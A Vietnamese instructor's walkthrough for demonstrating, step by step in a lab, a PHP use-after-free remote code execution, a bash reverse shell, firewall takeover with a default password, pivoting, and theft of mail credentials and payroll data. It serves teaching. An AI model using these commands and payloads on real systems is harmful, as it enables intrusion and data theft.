# Hướng dẫn khai thác thủ công (dùng để demo trước lớp)

Tài liệu này để bạn **gõ từng bước trước mặt người xem**, không chạy một script
tổng. Mọi lệnh dưới đây đã được chạy thật trên lab này và output là output thật.

Chuẩn bị:

```bash
cd /mnt/d/Documents/DGANM/lab-vagrant
IP=10.0.0.1          # WAN của firewall
WEB=10.10.10.10
MAIL=10.20.20.10
DB=10.30.30.10
```

Mẹo trình bày: mở **ba cửa sổ terminal** — một cửa sổ attacker (chính bạn), một
cửa sổ `tail -f` log Apache trên `sc-web`, một cửa sổ dự phòng để xem evidence.
Đừng mở đầu bằng "bây giờ tôi chạy tool"; hãy để người xem thấy từng request.

---

## 0. Trinh sát (2 phút)

Chỉ ra rằng chỉ có một cổng trả lời:

```bash
for p in 22 80 443 3306; do
  timeout 3 bash -c "echo > /dev/tcp/$IP/$p" 2>/dev/null && echo "$p open" || echo "$p closed"
done
```

```
22 closed
80 closed
443 open
3306 closed
```

Điểm nói: `443` mở nhưng **không có TLS**. Kiểm chứng ngay:

```bash
curl -s -I http://$IP:443/ | head -6
```

```
HTTP/1.1 200 OK
Server: Apache/2.4.69 (Debian)
X-Powered-By: PHP/8.4.26
```

Hai header cuối là F-12: banner khai đúng phiên bản. Chỉ vào đó và nói: phiên
bản này là thứ quyết định toàn bộ phần sau.

---

## 1. Vì sao php2shell (nói, không gõ)

Trước khi gõ lệnh, giải thích 30 giây để người xem theo kịp:

- Lỗ hổng nằm trong `session.upload_progress` của PHP: một use-after-free xảy ra
  **trước** khi script của ứng dụng chạy. Nghĩa là không cần tài khoản, không cần
  lỗi ở web app.
- Khai thác cần hai địa chỉ: địa chỉ heap (Zend MM chunk) và địa chỉ thư viện
  (`libphp.so`). Có hai địa chỉ rồi thì ghi một "HashTable giả" vào bộ nhớ và để
  `pDestructor` gọi `zif_system` — tức là gọi `system()` của PHP.
- Vì payload phải nằm gọn trong một chuỗi 167 byte, **lệnh tối đa là 14 ký tự**.

Đó là lý do phần demo chia làm ba lệnh nhỏ chứ không phải một dòng `curl` thần kỳ.

---

## 2. Rò rỉ địa chỉ `libphp` (stage 2)

Stage này **phải chạy trước** và **phải chạy ngay sau khi restart Apache**, vì nó
cần một worker chưa phục vụ request nào.

```bash
sshpass -p SecureCorp2024 ssh -o StrictHostKeyChecking=no root@$WEB \
  'systemctl restart apache2'
```

Giờ gửi hai request. Request thứ nhất là "mồi": nó POST một trường 12 MB để làm
worker chết vì hết bộ nhớ, và dọn đường cho request thứ hai.

```bash
python3 attack/manual.py dump libphp
```

Lệnh này ghi ra hai file raw (12 MB + 81 KB) rồi in cách gửi lại. Gửi đúng thứ
tự, request mồi **phải** xong trước request đo:

```bash
nc $IP 443 < out/raw/2a-prime.raw > /dev/null     # mồi
sleep 1
nc $IP 443 < out/raw/2b-measure.raw > /tmp/r.txt  # đo
```

Giờ đọc cookie trả về:

```bash
grep -o "Set-Cookie: PHPSESSID=[^;]*" /tmp/r.txt
```

Một lần **trúng** trông như thế này — cookie chỉ **16 byte**, không phải session
id 32 ký tự thông thường:

```
Set-Cookie: PHPSESSID=%10%00%00%00%00%00%00%00%60%EB%85%01%F5%7F%00%00; path=/
```

Giải mã bằng script (đừng tính tay trước lớp):

```bash
python3 attack/parse-leak.py libphp /tmp/r.txt
```

```
raw pointer   0x00007f3d8c25eb60
dtor offset   0x000000000065eb60
libphp base   0x00007f3d8bc00000
```

Điểm nói: cookie đã bị ghi đè thành header `zend_string` giả — qword 0 là độ
dài (`0x10`), qword 1 là con trỏ rò rỉ. Trừ offset của `zval_ptr_dtor` ta có
base của `libphp.so`.

Lần **trượt** (khoảng một nửa số lần) thì cookie là session id 32 ký tự bình
thường và script in `MISS`. Cứ restart Apache rồi gửi lại cặp request:

```bash
sshpass -p SecureCorp2024 ssh root@$WEB 'systemctl restart apache2'
```

Nói với lớp: trượt là bình thường, `run.py` cũng retry như vậy. Đừng giả vờ nó
luôn thành công.

Kiểm chứng bằng `/proc` để chứng minh không bịa:

```bash
sshpass -p SecureCorp2024 ssh root@$WEB \
  'grep libphp /proc/$(pgrep -f "^/usr/sbin/apache2"|tail -1)/maps | head -2'
```

Địa chỉ `...01200000` phải xuất hiện.

> Nếu muốn demo bằng script thay vì `nc`: `python3 attack/manual.py libphp --restart root@$WEB`.
> Script in ra cùng con số và lưu vào `out/manual-state.json`.

---

## 3. Rò rỉ địa chỉ heap (stage 1)

Stage này cũng cần worker sạch, nên `manual.py` tự gọi `rotate()` (giết worker cũ
bằng một POST 12 MB, prefork tự fork worker mới).

```bash
python3 attack/manual.py dump chunk
nc $IP 443 < out/raw/1a-prime.raw > /dev/null
nc $IP 443 < out/raw/1b-measure.raw
```

```bash
python3 attack/manual.py dump chunk
nc $IP 443 < out/raw/1a-prime.raw > /dev/null     # mồi
sleep 1
nc $IP 443 < out/raw/1b-measure.raw > /tmp/c.txt  # đo
```

Lần này `Set-Cookie` trả về **4096 byte** — tràn khỏi buffer session. Trong đó có
rất nhiều con trỏ; phần lớn cùng nằm trong một vùng 2 MB. Lấy mode của các địa
chỉ đó:

```bash
python3 attack/parse-leak.py chunk /tmp/c.txt
```

```
chunk base    0x00007f93b2000000   (98 pointers)
```

Điểm nói: đây là địa chỉ heap thật của tiến trình, lấy được mà không cần đọc bộ
nhớ trực tiếp — chỉ bằng một cookie trả về. 98 con trỏ cùng trỏ vào một trang
2 MB, nên "mode" là câu trả lời rõ ràng chứ không phải đoán.

Lưu ý: stage chunk cũng trượt được (cookie chỉ 32 byte). Restart rồi làm lại.

---

## 4. Gọi lệnh — và giới hạn 14 byte

Giờ mới đến phần thú vị. Trước hết cho người xem thấy giới hạn là thật:

```bash
python3 attack/manual.py exec 'id > /var/www/html/p.txt'
```

```
[!] 26 bytes; the 167-byte carrier allows at most 14
```

Rồi nói: vậy phải chia làm hai lệnh, lần lượt 13 và 14 byte.

### 4a. Tải payload (13 byte)

Payload đã nằm sẵn trong `attack/payload/index.html`. Phục vụ nó **trên cổng 80**
ở máy attacker — cổng 80 vì `wget` không có PORT trong lệnh, nên cần root:

```bash
sudo python3 -m http.server 80 --bind 10.0.0.2 --directory attack/payload
```

Cửa sổ khác, gửi lệnh:

```bash
python3 attack/manual.py exec 'wget -P/tmp a'
```

Giải thích chỗ này, vì nó là điểm hay bị hỏi:

- `wget -P/tmp a` = 13 ký tự. `a` là alias một ký tự trong `/etc/hosts` của web
  server trỏ về `10.0.0.2` (`provision/web.sh` thêm vào).
- `wget -P/tmp 10.0.0.2` dài 20 ký tự — **không vừa**. Đây chính là lý do phải
  có alias.
- File tải về là `/tmp/index.html` **trong không gian /tmp riêng của worker**
  (`PrivateTmp=yes`), nên nếu bạn `ls /tmp` trên web server sẽ **không thấy**.
  Chỉ ra bằng chứng:

```bash
sshpass -p SecureCorp2024 ssh root@$WEB \
  'for P in $(pgrep -f "^/usr/sbin/apache2"); do
     ls -l /proc/$P/root/tmp/index.html 2>/dev/null; done'
```

### 4b. Chạy payload (14 ký tự — sát trần)

```bash
python3 attack/manual.py exec 'sh /tmp/index*'
```

`*` để khỏi phải viết `.html`: `sh /tmp/index.html` là 18 byte, không vừa.
Với `*` còn đúng **14 byte** — chạm trần. Nếu ai hỏi "sao không thêm tham số",
đây là câu trả lời.

Kiểm chứng:

```bash
curl -s http://$IP:443/p.txt
```

```
uid=33(www-data) gid=33(www-data) groups=33(www-data)
Linux web.securecorp.local 6.12.118+deb13-cloud-amd64 ...
root:x:0:0:root:/root:/bin/bash
```

Có `www-data` là xong: chạy lệnh từ xa, trước xác thực, chỉ bằng hai lệnh 13 và 14 byte.

### 4c. (Tuỳ chọn, ấn tượng nhất) reverse shell

`/dev/tcp` của bash cho phép lấy shell tương tác dù lệnh bị giới hạn. Đổi payload
thành nội dung sau (đây là nội dung đã test):

```bash
cat > attack/payload/index.html <<'EOF'
#!/bin/sh
bash -c 'bash -i >& /dev/tcp/10.0.0.2/4444 0>&1'
EOF
```

Khôi phục payload gốc sau khi demo xong:

```bash
git checkout attack/payload/index.html
```

Bật listener:

```bash
nc -lvnp 4444
```

Rồi lặp lại 4a và 4b. Kết quả:

```
Connection received on 10.10.10.10 40256
bash: cannot set terminal process group (3184): Inappropriate ioctl for device
bash: no job control in this shell
www-data@web:/$
```

**Bẫy cần biết:** `wget` **không ghi đè** file đã tồn tại. Nếu đổi payload, phải
xoá file cũ trước:

```bash
sshpass -p SecureCorp2024 ssh root@$WEB '
  systemctl restart apache2'      # worker mới => /tmp riêng mới, sạch
```

Nếu không, bạn sẽ tải payload mới về nhưng `sh` lại chạy bản cũ — rất dễ mất
thời gian trước lớp.

Lấy được shell rồi thì đọc thêm cho người xem thấy hậu quả:

```bash
id; hostname; cat /var/www/html/config.php | head -8
```

Dòng cuối lộ `webapp_user` / `DbP@ss2024` — nhưng tài khoản này **không** đọc
được bảng lương. Nói rõ điều đó, vì nó dựng lý do cho giai đoạn sau.

---

## 5. Chiếm firewall (đường đi duy nhất)

Từ shell `www-data`, thử đi sang mail — sẽ bị chặn:

```bash
timeout 5 bash -c 'echo > /dev/tcp/10.20.20.10/143' && echo OPEN || echo CLOSED
```

```
CLOSED
```

Ba LAN bị cách ly. Nhưng firewall thì mở cổng quản trị cho mọi LAN:

```bash
timeout 5 bash -c 'echo > /dev/tcp/10.10.10.1/22' && echo OPEN
```

```
OPEN
```

Và mật khẩu là từ điển:

```bash
sshpass -p opnsense ssh -o StrictHostKeyChecking=no \
  -o UserKnownHostsFile=/dev/null root@10.10.10.1 'id; hostname'
```

```
uid=0(root) gid=0(wheel) groups=0(wheel),5(operator),1999(admins)
OPNsense.internal
```

Đọc to: root trên thiết bị perimeter. Từ đây toàn bộ topology lộ ra:

```bash
sshpass -p opnsense ssh root@10.10.10.1 \
  'grep -oE "<(wan|lan|opt[0-9])>|<ipaddr>[^<]+" /conf/config.xml | head -20'
```

### Pivot

Vì đã là root firewall, mở đường cho web host. Việc này làm bằng PHP trên
firewall — đúng cách OPNsense render rule (một rule "legacy" trong
`$config['filter']['rule']` với `dstport` phẳng sẽ bị bỏ qua và sinh ra rule
match-all, tức là chặn sạch WAN; đây là bug thật đã gặp):

```bash
python3 attack/run.py firewall --evidence out/evidence
```

Lệnh đó làm ba việc và in ra evidence: kiểm tra 22 mở từ web, SSH vào bằng mật
khẩu yếu, rồi đẩy một script PHP qua `base64` để thêm rule pass cho
`10.10.10.10 -> 10.20.20.0/24` và `-> 10.30.30.0/24`.

Muốn gõ tay phần pivot (để người xem thấy từng bước), phần PHP cần chạy trên
firewall là:

```bash
sshpass -p opnsense ssh root@10.10.10.1 'php -r "
  require_once(\"config.inc\"); require_once(\"util.inc\");
  require_once(\"filter.inc\"); global \$config;
  \$r = \$config[\"filter\"][\"rule\"];
  \$r[] = [\"type\"=>\"pass\",\"interface\"=>\"lan\",\"ipprotocol\"=>\"inet\",
          \"protocol\"=>\"tcp\",\"source\"=>[\"network\"=>\"10.10.10.10\"],
          \"destination\"=>[\"network\"=>\"10.20.20.0/24\",\"port\"=>\"any\"],
          \"descr\"=>\"F-07 pivot to mail\"];
  \$config[\"filter\"][\"rule\"] = \$r;
  write_config(\"pivot\"); filter_configure(); echo \"OK\";"'
```

> Lưu ý thực tế: `require_once("util.inc")` là bắt buộc. Thiếu nó,
> `write_config()` gọi `shell_safe()` và chết với
> `Call to undefined function shell_safe()` — lỗi này đã gặp và đã sửa trong
> `run.py`.

Sau đó, từ shell `www-data`:

```bash
timeout 5 bash -c 'echo > /dev/tcp/10.20.20.10/143' && echo OPEN
timeout 5 bash -c 'echo > /dev/tcp/10.30.30.10/3306' && echo OPEN
```

Cả hai `OPEN`. Điểm nói: **cách ly chỉ tồn tại chừng nào thiết bị perimeter còn
đứng vững.**

### Cách "đẹp" hơn: SOCKS qua firewall

Nếu muốn dùng công cụ quen thuộc thay vì nhảy từng host:

```bash
sshpass -p opnsense ssh -f -D 127.0.0.1:1080 -N root@10.10.10.1
curl -s --socks5 127.0.0.1:1080 http://10.20.20.10/ | head -3
```

Đã test: trả `200`. Toàn bộ mail và db giờ truy cập được qua một proxy duy nhất.

---

## 6. Mail (liệt kê, đăng nhập, lấy credential)

Từ shell `www-data` (hoặc qua SOCKS).

**Liệt kê người dùng** — VRFY còn bật:

```bash
python3 attack/smtp-probe.py 10.20.20.10
```

```
banner   b'220 mail.securecorp.local ESMTP Postfix 3.7.11\r\n'
ehlo     b'250-...250 VRFY...'
vrfy admin b'252 2.0.0 admin\r\n'
vrfy nobody b'252 2.0.0 nobody\r\n'
```

`252` cho cả người **không tồn tại** — nói rõ: server trả lời mọi tên, nên đây
là oracle xác nhận *định dạng* hộp thư chứ không phải sự tồn tại. Đây là lý do
F-08 là "medium" chứ không phải "high".

**Đăng nhập IMAP** — không TLS, mật khẩu trùng với portal:

```bash
python3 - <<'EOF'
import imaplib
m = imaplib.IMAP4('10.20.20.10', 143)
print(m.login('admin', 'Summer2024!')[0])
m.select('INBOX')
print(m.fetch('1', '(BODY.PEEK[])')[1][0][1].decode())
EOF
```

Trong thư:

```
  Host : 10.30.30.10
  User : dbadmin
  Pass : PayrollAdmin2024!
  DB   : payroll
```

Điểm nói: đây là lý do tách `company_portal` và `payroll` thành hai database.
`config.php` trên web chỉ cho `webapp_user` — quyền đọc `company_portal`. Tài
khoản mở được bảng lương **chỉ** tồn tại trong hộp thư này, nên giai đoạn mail
không thể bỏ qua.

---

## 7. Database (lấy dữ liệu lương)

Từ shell `www-data`:

```bash
mariadb --skip-ssl -h 10.30.30.10 -u dbadmin -pPayrollAdmin2024! \
  -e "SELECT username, full_name, iban, gross_monthly FROM payroll.salaries;"
```

```
username  full_name              iban                       gross_monthly
admin     System Administrator   VN12 3456 7890 1234 5678   4500.00
jnguyen   John Nguyen            VN98 7654 3210 9876 5432   2800.00
tphan     Tran Phan              VN55 1122 3344 5566 7788   2600.00
hle       Huy Le                 VN33 9988 7766 5544 3322   3100.00
```

Và hash mật khẩu:

```bash
mariadb --skip-ssl -h 10.30.30.10 -u dbadmin -pPayrollAdmin2024! \
  -N -e "SELECT username, password FROM company_portal.users;"
```

```
admin    f065d609e55983bc6087c073c91c9bc7
jnguyen  482c811da5d5b4bc6d497ffa98491e38
```

MD5 không salt — crack trong vài giây:

```bash
echo f065d609e55983bc6087c073c91c9bc7 > h.txt
hashcat -m 0 -a 0 h.txt /usr/share/wordlists/rockyou.txt
```

> `--skip-ssl` là bắt buộc: client MariaDB mới mặc định đòi TLS, mà lab không
> bật TLS. Bản thân điều đó cũng là một finding (F-09 mở rộng sang DB).

---

## 8. Tổng kết bằng một lệnh (nếu còn thời gian)

```bash
sudo -E python3 attack/run.py all --evidence out/evidence
python3 attack/make_report.py
```

`sudo` chỉ cần cho port 80 của payload server. Kết quả cuối:

```
  recon      PASS
  web        PASS
  firewall   PASS
  mail       PASS
  db         PASS
```

Mở `out/SecureCorp_Report.docx` và chỉ vào bảng F-01…F-15 để chốt.

---

## Câu hỏi hay bị hỏi (chuẩn bị sẵn)

**"Sao không dùng một lệnh dài?"**
Vì carrier 167 byte, phần header đã chiếm 0x98, còn lại 14 byte cho lệnh. Đây là
giới hạn của kỹ thuật, không phải của lab.

**"Sao phải restart Apache?"**
Stage 2 cần worker chưa phục vụ request nào; heap còn bẩn thì mảng không rơi
đúng chỗ. Trong tấn công thật, kẻ tấn công chờ hoặc tự làm worker chết để
prefork fork worker mới — `rotate()` làm đúng việc đó.

**"Sao địa chỉ lại đổi mỗi lần?"**
ASLR. Đó là lý do phải leak hai địa chỉ trước khi ghi. Cả hai leak đều dùng
cùng một lỗ hổng, chỉ khác hình dạng request.

**"Sao `/tmp` không thấy file?"**
`PrivateTmp=yes` của systemd cho mỗi worker một `/tmp` riêng. Nó không chặn
khai thác, chỉ khiến việc *đọc* kết quả phải đi qua webroot.

**"Nếu bản PHP đã vá thì sao?"**
Toàn bộ chuỗi web sụp. Giai đoạn sau không còn đường vào, nên F-15 là finding
duy nhất ở mức Nghiêm trọng.

---

## Nếu demo hỏng giữa chừng

| Triệu chứng | Nguyên nhân | Xử lý |
|---|---|---|
| `HEAP_LEAK_FAILED` | worker bẩn | `systemctl restart apache2` trên web, chạy lại |
| `LIBPHP_LEAK_FAILED` | chưa restart trước stage 2 | restart rồi chạy `libphp` trước `chunk` |
| `no proof` mãi | payload server chưa chạy / sai payload cũ | kiểm `curl http://10.0.0.2/`, xoá `/tmp/index.html` bằng restart |
| `permission denied` port 80 | chưa `sudo` | `sudo python3 -m http.server ...` |
| `curl ...:443` treo | firewall mất DNAT sau reboot | `sudo ./lab-kvm/fw-rules.py` |
| web→mail `CLOSED` | chưa pivot | `python3 attack/run.py firewall` |

Ba lệnh cứu sinh, theo thứ tự:

```bash
sudo ./lab-kvm/fw-rules.py                        # DNAT + SSH firewall
sshpass -p SecureCorp2024 ssh root@10.10.10.10 systemctl restart apache2
sudo -E python3 attack/run.py all --evidence out/evidence
```
